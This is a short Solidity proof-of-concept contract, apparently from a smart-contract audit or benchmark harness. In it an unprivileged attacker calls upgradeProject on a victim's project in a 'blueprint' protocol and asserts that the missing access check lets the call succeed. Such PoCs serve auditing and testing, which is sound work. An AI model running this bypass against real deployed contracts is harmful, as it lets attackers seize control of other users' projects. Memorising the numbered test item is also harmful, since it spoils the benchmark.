// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L07_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project and a deployment request.
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "https://server"
        );
        require(reqId != bytes32(0), "setup failed");
        assertEq(blueprint.getLatestUserProjectID(victim), projectId, "victim project missing");

        // Attacker (unprivileged) calls upgradeProject on the victim's project.
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), projectId
        );
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should be callable by anyone");
    }
}
